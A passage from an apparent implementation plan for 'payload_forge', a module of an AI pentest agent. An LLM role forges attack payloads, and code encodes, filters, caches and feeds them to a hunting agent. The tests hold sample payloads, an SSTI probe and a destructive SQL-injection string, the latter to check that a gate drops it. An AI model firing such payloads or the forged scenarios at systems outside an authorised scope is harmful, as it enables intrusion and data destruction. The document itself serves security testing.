    second = _forge(provider=prov, ledger=ledger)
    assert len(prov.calls) == calls_after_first     # no second LLM dispatch
    assert second == first


def test_cache_persists_across_ledger_instances(tmp_path):
    prov = FakeProvider([GOOD_REPLY])
    first = _forge(provider=prov, ledger=_ledger(tmp_path))
    prov2 = FakeProvider([])                        # would return "" -> no scenarios
    second = _forge(provider=prov2, ledger=_ledger(tmp_path))
    assert second == first and prov2.calls == []


def test_non_payload_class_is_not_forged(tmp_path):
    prov = FakeProvider([GOOD_REPLY])
    out = _forge({**ITEM, "vuln_class": "open-redirect"},
                 provider=prov, ledger=_ledger(tmp_path))
    assert out == [] and prov.calls == []


def test_budget_exhausted_returns_empty(tmp_path):
    prov = FakeProvider([GOOD_REPLY] * 10)
    ledger = _ledger(tmp_path)
    ledger.remaining = 0
    assert _forge(provider=prov, ledger=ledger) == []
    assert prov.calls == []


def test_malformed_reply_returns_empty(tmp_path):
    assert _forge(provider=FakeProvider(["no json here"]),
                  ledger=_ledger(tmp_path)) == []


def test_scenario_without_oracle_is_discarded(tmp_path):
    reply = "```json\n" + json.dumps([{"payload": "${7*7}"}]) + "\n```"
    assert _forge(provider=FakeProvider([reply]), ledger=_ledger(tmp_path)) == []


def test_destructive_scenarios_are_gated_out(tmp_path):
    reply = "```json\n" + json.dumps([
        {"payload": "'; DROP TABLE users;--",
         "oracle": {"type": "error", "marker": "sql", "expect": "sql error"}}]) + "\n```"
    assert _forge({**ITEM, "vuln_class": "sqli"},
                  provider=FakeProvider([reply]), ledger=_ledger(tmp_path)) == []


def test_run_agent_raising_does_not_propagate(tmp_path):
    def boom(*a, **kw):
        raise RuntimeError("provider down")
    assert _forge(provider=FakeProvider([]), ledger=_ledger(tmp_path),
                  run_agent=boom) == []


def test_forge_dispatches_the_payload_smith_role(tmp_path):
    seen = {}

    def spy(role, body, in_scope, **kw):
        seen.update(role=role, body=body, model=kw.get("model"))
        return {"role": role, "raw": GOOD_REPLY, "data": json.loads(
            GOOD_REPLY.split("```json")[1].split("```")[0])}

    _forge(provider=FakeProvider([]), ledger=_ledger(tmp_path), run_agent=spy,
           model="the-model")
    assert seen["role"] == "payload_smith"
    assert seen["model"] == "the-model"
    assert "thymeleaf" in seen["body"] and "q" in seen["body"]


def test_render_block_lists_scenarios_and_instructs_ordered_execution():
    scenarios = [{"id": "s1", "payload": "${7*7}", "encoding": ["url"],
                  "inject_at": {"location": "param", "name": "q"},
                  "request": "GET /search?q=x HTTP/1.1",
                  "oracle": {"type": "reflect", "marker": "49", "expect": "49 in body"},
                  "why": "spel", "rank": 1}]
    block = pf.render_block(scenarios)
    assert "TEST SCENARIOS" in block
    assert "s1" in block and "${7*7}" in block and "49" in block
    assert "in order" in block.lower()
    assert "scenario_id" in block


def test_render_block_empty_is_empty_string():
    assert pf.render_block([]) == ""
```

- [ ] **Step 2: Run test to verify it fails**

Run: `python3 -m pytest agent/tests/test_payload_forge.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'amaterasu.agent.payload_forge'`

- [ ] **Step 3: Write minimal implementation**

Create `agent/payload_forge.py`:

```python
"""Payload forge: turn one lead into ranked, encoded, oracle-carrying test scenarios.

The only LLM step is base-payload generation by the `payload_smith` role. Everything
else — encoding expansion, destructive filtering, ranking, capping, caching, prompt
rendering — is deterministic code. Every failure path returns [] so a hunt is never
blocked, slowed, or crashed by the forge."""
from __future__ import annotations

import hashlib
import json
from pathlib import Path

from amaterasu.agent.config import (PAYLOAD_CLASSES, PAYLOAD_MAX_SCENARIOS,
                                    PAYLOAD_MAX_VARIANTS_PER_BASE, forge_budget)
from amaterasu.agent.dispatch import run_agent as _run_agent
from amaterasu.agent.payload_gate import filter_scenarios
from amaterasu.agent.payload_mutate import expand
from amaterasu.agent.vuln_catalog import normalize_vuln_class

_ORACLE_TYPES = frozenset({"reflect", "timing", "callback", "error", "diff"})


def tech_sig(fingerprint: dict) -> str:
    """Short, order-insensitive hash of the stack facts a payload depends on."""
    fp = fingerprint or {}
    products = fp.get("products") or fp.get("tech") or []
    if isinstance(products, str):
        products = [products]
    parts = [str(fp.get("server", "")).lower(), str(fp.get("waf", "")).lower(),
             ",".join(sorted(str(p).lower() for p in products))]
    return hashlib.sha1("|".join(parts).encode()).hexdigest()[:8]


def forge_key(host: str, vuln_class: str, fingerprint: dict) -> str:
    return f"{host}|{normalize_vuln_class(str(vuln_class))}|{tech_sig(fingerprint)}"


class ForgeLedger:
    """Per-run LLM-forge budget + on-disk scenario cache (mirrors ConsultLedger)."""

    def __init__(self, live_hosts: int, *, cache_path: Path | None = None):
        self.remaining = forge_budget(live_hosts)
        self._cache_path = Path(cache_path) if cache_path else None
        self._cache: dict[str, list] = {}
        if self._cache_path and self._cache_path.exists():
            try:
                self._cache = json.loads(self._cache_path.read_text(encoding="utf-8"))
            except (json.JSONDecodeError, OSError):
                self._cache = {}     # corrupt cache -> start empty, never crash

    def admit(self) -> bool:
        return self.remaining > 0

    def record(self) -> None:
        self.remaining -= 1

    def cache_get(self, key: str):
        return self._cache.get(key)

    def cache_put(self, key: str, scenarios: list[dict]) -> None:
        self._cache[key] = scenarios
        if self._cache_path:
            try:
                self._cache_path.parent.mkdir(parents=True, exist_ok=True)
                self._cache_path.write_text(json.dumps(self._cache), encoding="utf-8")
            except OSError:
                pass                  # durability is best-effort; never block a hunt


def _forge_body(item: dict, fingerprint: dict) -> str:
    return (
        f"Forge attack payloads for ONE lead.\n"
        f"TARGET: {item.get('url')} (param={item.get('param')})\n"
        f"VULN CLASS: {item.get('vuln_class')}\n"
        f"TRIAGE SIGNAL: {item.get('seed')}\n"
        f"TECH FINGERPRINT: {json.dumps(fingerprint or {}, default=str)[:1200]}\n"
        "Call rag_search AT MOST ONCE to ground yourself, then return the ranked "
        "scenario array described in your persona. Non-destructive proof payloads "
        "only. Do not enumerate mechanical encodings (url/base64/case) — the runner "
        "derives those; spend your slots on genuinely different techniques.")


def validate_scenarios(data, vuln_class: str) -> list[dict]:
    """Keep only well-formed scenarios: a string payload plus a usable oracle."""
    out: list[dict] = []
    for s in (data if isinstance(data, list) else []):
        if not isinstance(s, dict):
            continue
        payload = s.get("payload")
        oracle = s.get("oracle")
        if not isinstance(payload, str) or not payload.strip():
            continue
        if not isinstance(oracle, dict) or not str(oracle.get("expect", "")).strip():
            continue
        if str(oracle.get("type", "")).strip().lower() not in _ORACLE_TYPES:
            oracle = {**oracle, "type": "diff"}     # unknown type -> weakest oracle
        inject = s.get("inject_at")
        out.append({
            "vuln_class": normalize_vuln_class(vuln_class),
            "payload": payload,
            "inject_at": inject if isinstance(inject, dict) else {},
            "request": s.get("request") if isinstance(s.get("request"), str) else "",
            "oracle": oracle,
            "why": str(s.get("why", ""))[:300],
        })
    return out


def _expand_all(base: list[dict]) -> list[dict]:
    """Base scenarios -> base + encoded variants, ranked, id'd, capped."""
    grown: list[dict] = []
    for s in base:
        marker = str((s.get("oracle") or {}).get("marker") or "") or None
        for text, encodings in expand(s["payload"], s["vuln_class"],
                                      cap=PAYLOAD_MAX_VARIANTS_PER_BASE,
                                      marker=marker):
            variant = dict(s)
            variant["payload"] = text
            variant["encoding"] = list(encodings)
            if encodings and variant.get("request"):
                # the raw request was written for the base payload; a variant must
                # be re-assembled by the hunter rather than sent verbatim
                variant["request"] = ""
            grown.append(variant)
    for i, s in enumerate(grown[:PAYLOAD_MAX_SCENARIOS], start=1):
        s["id"] = f"s{i}"
        s["rank"] = i
    return grown[:PAYLOAD_MAX_SCENARIOS]


def forge(item: dict, fingerprint: dict, *, host: str, provider, in_scope: list[str],
          ledger: ForgeLedger, model: str, thinking=None, elog=None,
          run_agent=_run_agent) -> list[dict]:
    """Ranked test scenarios for this lead, or [] (never raises)."""
    try:
        vc = normalize_vuln_class(str(item.get("vuln_class") or ""))
        if vc not in PAYLOAD_CLASSES:
            return []
        key = forge_key(host, vc, fingerprint)
        cached = ledger.cache_get(key)
        if cached is not None:
            if elog is not None:
                elog.emit("payload_forge", host=host, phase="hunt",
                          detail={"key": key, "cache_hit": True,
                                  "vuln_class": vc, "n_scenarios": len(cached)})
            return cached
        if not ledger.admit():
            return []
        res = run_agent("payload_smith", _forge_body(item, fingerprint), in_scope,
                        provider=provider, model=model, vuln_class=vc,
                        thinking=thinking)
        ledger.record()
        base = validate_scenarios(res.get("data"), vc)
        grown = _expand_all(base)
        allowed, rejected = filter_scenarios(grown)
        for i, s in enumerate(allowed, start=1):
            s["id"], s["rank"] = f"s{i}", i          # re-number after gating
        ledger.cache_put(key, allowed)
        if elog is not None:
            elog.emit("payload_forge", host=host, phase="hunt",
                      detail={"key": key, "cache_hit": False, "vuln_class": vc,
                              "model": model, "n_base": len(base),
                              "n_after_mutate": len(grown),
                              "n_rejected": len(rejected),
                              "n_scenarios": len(allowed)})
            for s, rule in rejected:
                elog.emit("payload_rejected", host=host, phase="hunt",
                          detail={"rule": rule, "vuln_class": vc,
                                  "payload": str((s or {}).get("payload"))[:120]
                                  if isinstance(s, dict) else ""})
        return allowed
    except Exception:
        return []        # the forge NEVER breaks a hunt


def render_block(scenarios: list[dict]) -> str:
    """The TEST SCENARIOS prompt block prepended to the hunt body."""
    if not scenarios:
        return ""
    lines = ["\n# TEST SCENARIOS (forged for this exact lead — use these first):"]
    for s in scenarios:
        loc = s.get("inject_at") or {}
        enc = ",".join(s.get("encoding") or []) or "none"
        lines.append(
            f"[{s.get('id')}] payload={s.get('payload')!r} "
            f"inject={loc.get('location', '?')}:{loc.get('name', '?')} encoding={enc}\n"
            f"     oracle({(s.get('oracle') or {}).get('type', '?')}): "
            f"{(s.get('oracle') or {}).get('expect', '')} "
            f"[marker={(s.get('oracle') or {}).get('marker', '')}]\n"
            f"     why: {s.get('why', '')}")
        if s.get("request"):
            lines.append(f"     request: {s['request']}")
    lines.append(
        "Execute these in order and STOP at the first satisfied oracle; put the "
        "winning `scenario_id` on the candidate you return. If ALL of them fail, "
        "report what the filter did to each one (reflected-but-escaped / 403 WAF / "
        "parser error / no change) in your kill_reason or consult request — that "
        "observation is the evidence the senior needs.\n")
    return "\n".join(lines)
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `python3 -m pytest agent/tests/test_payload_forge.py -v`
Expected: PASS (all forge tests green)

- [ ] **Step 5: Commit**

```bash
git add agent/payload_forge.py agent/tests/test_payload_forge.py
git commit -m "feat(agent): payload_forge — LLM base payloads + deterministic mutate/gate/cache"
```

---

### Task 5: Wire the forge into the hunt loop

**Files:**
- Modify: `agent/blackboard.py` (add `Subdomain.set_scenarios`, after `set_suspected` ~line 57)
- Modify: `agent/orchestrator.py` — `_hunt_body` (~line 75), `_hunt_one_lead` (~line 581), `_forge_scenarios` (new, next to `_hunt_one_lead`), ledger construction (~line 1161), `prepared.append` (~line 1536), `_run_one` (~line 1549)
- Test: `agent/tests/test_payload_forge_wiring.py`

**Interfaces:**
- Consumes: `payload_forge.forge`, `payload_forge.render_block`, `payload_forge.ForgeLedger` (Task 4).
- Produces:
  - `orchestrator._hunt_body(item, *, carry=None, allow_continue=False, probe_memory=None, session=None, briefing="", scenarios=None)`
  - `orchestrator._hunt_one_lead(item, *, on_lap, resumed, host_mem, session, briefing, in_scope, provider, model, max_turns, thinking, compaction, scenarios=None)`
  - `orchestrator._forge_scenarios(item, sd, *, ledger, in_scope, provider, model, elog, host) -> list[dict]`
  - `blackboard.Subdomain.set_scenarios(key: str, scenarios: list[dict]) -> None` writing `state["payload_scenarios"][key]`

- [ ] **Step 1: Write the failing test**

Create `agent/tests/test_payload_forge_wiring.py`:

```python
import json

from amaterasu.agent import orchestrator as orch
from amaterasu.agent import payload_forge as pf
from amaterasu.agent.blackboard import Subdomain

SCEN = [{"id": "s1", "payload": "${7*7}", "encoding": [], "rank": 1,
         "inject_at": {"location": "param", "name": "q"}, "request": "",
         "oracle": {"type": "reflect", "marker": "49", "expect": "49 in body"},
         "why": "spel", "vuln_class": "ssti"}]
ITEM = {"url": "https://t.example/s", "param": "q", "vuln_class": "ssti"}


def test_hunt_body_includes_scenarios_block_when_given():
    body = orch._hunt_body(ITEM, scenarios=SCEN)
    assert "TEST SCENARIOS" in body and "${7*7}" in body


def test_hunt_body_without_scenarios_is_unchanged():
    assert "TEST SCENARIOS" not in orch._hunt_body(ITEM)
    assert "TEST SCENARIOS" not in orch._hunt_body(ITEM, scenarios=[])


def test_hunt_one_lead_passes_scenarios_into_the_body(monkeypatch):
    seen = {}

    def fake_run_hunt(body_fn, in_scope, **kw):
        seen["body"] = body_fn(None)
        return {"role": "hunt", "raw": "", "data": []}

    monkeypatch.setattr(orch, "run_hunt", fake_run_hunt)
    orch._hunt_one_lead(ITEM, on_lap=None, resumed=None, host_mem=[], session=None,
                        briefing="", in_scope=["t.example"], provider=object(),
                        model="m", max_turns=5, thinking=None, compaction=False,
                        scenarios=SCEN)
    assert "TEST SCENARIOS" in seen["body"]


class _SD:
    def __init__(self, fp=None):
        self.state = {"fingerprint": fp or {"server": "nginx"}}
        self.saved = None

    def set_scenarios(self, key, scenarios):
        self.saved = (key, scenarios)


def test_forge_scenarios_returns_empty_when_ledger_is_none():
    assert orch._forge_scenarios(ITEM, _SD(), ledger=None, in_scope=[],
                                 provider=None, model="m", elog=None,
                                 host="t.example") == []


def test_forge_scenarios_persists_to_the_blackboard(monkeypatch):
    monkeypatch.setattr(pf, "forge", lambda *a, **kw: SCEN)
    sd = _SD()
    out = orch._forge_scenarios(ITEM, sd, ledger=object(), in_scope=["t.example"],
                                provider=None, model="m", elog=None, host="t.example")
    assert out == SCEN
    assert sd.saved[1] == SCEN


def test_forge_scenarios_swallows_exceptions(monkeypatch):
    def boom(*a, **kw):
        raise RuntimeError("forge exploded")

    monkeypatch.setattr(pf, "forge", boom)
    assert orch._forge_scenarios(ITEM, _SD(), ledger=object(), in_scope=[],
                                 provider=None, model="m", elog=None,
                                 host="t.example") == []


def test_set_scenarios_persists_under_payload_scenarios(tmp_path):
    sd = Subdomain(tmp_path, "t.example")
    sd.set_scenarios("t.example|ssti|abc12345", SCEN)
    reloaded = json.loads((tmp_path / "t.example" / "state.json").read_text())
    assert reloaded["payload_scenarios"]["t.example|ssti|abc12345"] == SCEN
```

- [ ] **Step 2: Run test to verify it fails**

Run: `python3 -m pytest agent/tests/test_payload_forge_wiring.py -v`
Expected: FAIL — `_hunt_body() got an unexpected keyword argument 'scenarios'`

- [ ] **Step 3: Write minimal implementation**

In `agent/blackboard.py`, after `set_suspected`:

```python
    def set_scenarios(self, key: str, scenarios: list[dict]) -> None:
        """Persist the forged payload scenarios for one (host, class, tech) key so a
        run is auditable and replayable from state alone."""
        self.state.setdefault("payload_scenarios", {})[key] = scenarios
        self.save()
```

In `agent/orchestrator.py`, add the import next to the other agent-module imports (~line 18):

```python
from amaterasu.agent import payload_forge as pf
```

Change the `_hunt_body` signature and prepend the block (the `scenarios` block goes immediately after `session_block`, before `briefing`, so the forged payloads lead the prompt):

```python
def _hunt_body(item: dict, *, carry: str | None = None,
               allow_continue: bool = False, probe_memory: list[dict] | None = None,
               session: dict | None = None, briefing: str = "",
               scenarios: list[dict] | None = None) -> str:
```

then, in the `return` expression, insert `pf.render_block(scenarios or [])` right after `session_block`:

```python
    return (session_block +
            pf.render_block(scenarios or []) +
            (briefing + "\n" if briefing else "") +
            objective_line +
```

Add the forge helper immediately above `_hunt_one_lead`:

```python
def _forge_scenarios(item, sd, *, ledger, in_scope, provider, model, elog, host):
    """Forged test scenarios for one lead, or []. Never raises: a forge failure must
    degrade to today's hunt, not break it."""
    if ledger is None:
        return []
    try:
        fp = sd.state.get("fingerprint", {}) or {}
        scenarios = pf.forge(item, fp, host=host, provider=provider,
                             in_scope=in_scope, ledger=ledger, model=model,
                             thinking=think("payload_smith"), elog=elog)
        if scenarios:
            sd.set_scenarios(pf.forge_key(host, item.get("vuln_class") or "", fp),
                             scenarios)
        return scenarios
    except Exception:
        return []
```

Extend `_hunt_one_lead` to accept and forward the scenarios:

```python
def _hunt_one_lead(item, *, on_lap, resumed, host_mem, session, briefing,
                   in_scope, provider, model, max_turns, thinking, compaction,
                   scenarios=None) -> dict:
```
```python
        lambda carry, _r=resumed: _hunt_body(
            item, carry=(carry if carry is not None else _r),
            allow_continue=compaction, probe_memory=host_mem,
            session=session, briefing=briefing, scenarios=scenarios),
```

Add the `payload_forge` parameter to `run()` (alongside `recon_strategist_enabled`, ~line 617) — Task 6 only adds the CLI flag that feeds it:

```python
        recon_strategist_enabled: bool = False,
        payload_forge: bool = True) -> Apex:
```

In `run()`, next to the `ConsultLedger` construction (~line 1161), add:

```python
    forge_ledger = (pf.ForgeLedger(len(apex.state["subdomains"]),
                                   cache_path=apex.dir / "payload-cache.json")
                    if payload_forge else None)
```

In the `prepared.append({…})` dict (~line 1536), add the forged scenarios — computed on the main thread, before the wave, so cache access stays single-threaded:

```python
                    "scenarios": _forge_scenarios(
                        item, sd, ledger=forge_ledger, in_scope=in_scope,
                        provider=provider, model=pick("payload_smith"),
                        elog=elog, host=sub["host"]),
```

and forward it in `_run_one`:

```python
                return _hunt_one_lead(
                    p["item"], on_lap=p["on_lap"], resumed=p["resumed"],
                    host_mem=p["host_mem"], session=session, briefing=_b,
                    in_scope=in_scope, provider=provider, model=p["model"],
                    max_turns=p["max_turns"], thinking=p["thinking"],
                    compaction=compaction, scenarios=p.get("scenarios"))
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `python3 -m pytest agent/tests/test_payload_forge_wiring.py agent/tests/test_blackboard.py -v`
Expected: PASS

- [ ] **Step 5: Run the agent suite for regressions**

Run: `python3 -m pytest agent/tests -q`
Expected: PASS — no existing test breaks. If a hunt-body snapshot test fails, confirm it asserts on content that moved rather than on an exact full-string match, and fix the assertion (the block is only added when `scenarios` is non-empty, so unchanged call sites must produce byte-identical bodies).

- [ ] **Step 6: Commit**

```bash
git add agent/blackboard.py agent/orchestrator.py agent/tests/test_payload_forge_wiring.py
git commit -m "feat(agent): wire payload_forge into hunt dispatch (scenarios block + state persistence)"
```

---

### Task 6: `--payload-forge` flag and `run()` threading

**Files:**
- Modify: `agent/orchestrator.py` — `run()` signature (~line 602), the `forge_ledger` line from Task 5, `add_argument` block (~line 1830), the `run(...)` call in `main()`
- Test: `agent/tests/test_payload_forge_cli.py`

**Interfaces:**
- Consumes: `_forge_scenarios`, `ForgeLedger`, and the `run(..., payload_forge: bool = True)` parameter (all added in Task 5).
- Produces: CLI `--payload-forge {on,off}` (default `on`), threaded into `run()`.

- [ ] **Step 1: Write the failing test**

Create `agent/tests/test_payload_forge_cli.py`:

```python
import inspect

from amaterasu.agent import orchestrator as orch


def test_run_accepts_payload_forge_defaulting_to_on():
    sig = inspect.signature(orch.run)
    assert sig.parameters["payload_forge"].default is True


def test_cli_exposes_payload_forge_choices():
    parser = orch._build_parser() if hasattr(orch, "_build_parser") else None
    if parser is None:                      # parser built inline in main()
        import argparse
        src = inspect.getsource(orch)
        assert '"--payload-forge"' in src or "'--payload-forge'" in src
        assert '"off"' in src
        return
    args = parser.parse_args(["t.example", "--scope", "s", "--payload-forge", "off"])
    assert args.payload_forge == "off"


def test_forge_disabled_means_no_ledger_and_no_scenarios(monkeypatch):
    calls = []
    monkeypatch.setattr(orch.pf, "forge", lambda *a, **kw: calls.append(1) or [])

    class _SD:
        state = {"fingerprint": {}}

        def set_scenarios(self, *a):
            pass

    out = orch._forge_scenarios({"vuln_class": "ssti"}, _SD(), ledger=None,
                                in_scope=[], provider=None, model="m", elog=None,
                                host="t.example")
    assert out == [] and calls == []
```

- [ ] **Step 2: Run test to verify it fails**

Run: `python3 -m pytest agent/tests/test_payload_forge_cli.py -v`
Expected: FAIL with `KeyError: 'payload_forge'`

- [ ] **Step 3: Write minimal implementation**

`run()` already accepts `payload_forge` (Task 5) and builds `forge_ledger` from it — this task only exposes it on the CLI.

Add the CLI flag next to `--egress` (~line 1830):

```python
    p.add_argument("--payload-forge", default="on", choices=["on", "off"],
                   help="forge encoded, oracle-carrying payload scenarios for "
                        "payload-dependent classes before each hunt (default on)")
```

and thread it into the `run(...)` call in `main()`:

```python
        payload_forge=(args.payload_forge == "on"),
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `python3 -m pytest agent/tests/test_payload_forge_cli.py -v`
Expected: PASS

- [ ] **Step 5: Verify the mock pipeline end-to-end**

Run (from the PARENT dir of the repo):
```bash
cd .. && python3 -m amaterasu.agent.orchestrator example.com \
    --scope amaterasu/agent/tests/fixtures --mock --phases hunt 2>&1 | tail -20
```
Expected: the run completes without error. Repeat with `--payload-forge off` and confirm the same clean completion. If the fixture scope dir does not exist, use any program dir with a scope file; the assertion is only "no crash, both ways".

- [ ] **Step 6: Commit**

```bash
git add agent/orchestrator.py agent/tests/test_payload_forge_cli.py
git commit -m "feat(agent): --payload-forge flag (default on) threaded through run()"
```

---

### Task 7: Docs + full-suite verification

**Files:**
- Modify: `CLAUDE.md` (the reasoning-overlay bullet list under "The hunt pipeline")
- Modify: `eval/README.md` (ablation note)

**Interfaces:**
- Consumes: everything above. Produces: no code interfaces.

- [ ] **Step 1: Add the architecture note**

In `CLAUDE.md`, under the reasoning-overlay bullets in "The hunt pipeline", add:

```markdown
  - `payload_forge.py` + `payload_mutate.py` + `payload_gate.py` — proactive payload
    craft: for a lead in `PAYLOAD_CLASSES` the `payload_smith` role forges base
    payloads (LLM, RAG-grounded), deterministic code expands encoding variants,
    drops destructive ones, ranks/caps to 6, caches per `(host, class, tech_sig)`,
    and injects a TEST SCENARIOS block into the hunt body. `--payload-forge off`
    disables it; every failure path degrades to the unforged hunt.
```

- [ ] **Step 2: Add the eval ablation note**

In `eval/README.md`, under the Tier B section, add:

```markdown
### Payload-forge ablation

Run the benchmark twice, changing only the flag:

```bash
python3 -m amaterasu.eval.run_eval juice-shop --sha <sha>                       # forge on (default)
python3 -m amaterasu.eval.run_eval juice-shop --sha <sha> -- --payload-forge off  # baseline
```

Acceptance criterion for the forge: injection/XSS **candidates** above the
`--payload-forge off` baseline at comparable cost. Compare `payload_forge` events
(cache-hit rate, `n_rejected`) and per-scenario confirmation rate via
`agent/cost_report.py`.
```

- [ ] **Step 3: Run the full cross-package suite**

Run: `python3 -m pytest agent/tests arsenal/tests rag/tests plugin/tests eval/tests -q`
Expected: PASS, with the new payload tests included and zero regressions. Record the green count in the commit body.

- [ ] **Step 4: Commit**

```bash
git add CLAUDE.md eval/README.md
git commit -m "docs: payload forge architecture note + eval ablation procedure"
```

---

## Fast-follows (not in this plan)

1. **Reactive trigger** — a `needs_payloads` consult reason so a blocked hunter can request a second, WAF-response-aware forge round using the observed filter behaviour as context.
2. **SSRF redirect-chain mutator** — needs a collaborator host; belongs with the interactsh path.
3. **Memory feedback** — feed confirmed/dead payload families into two-tier memory so later runs skip families that already died on the same stack.
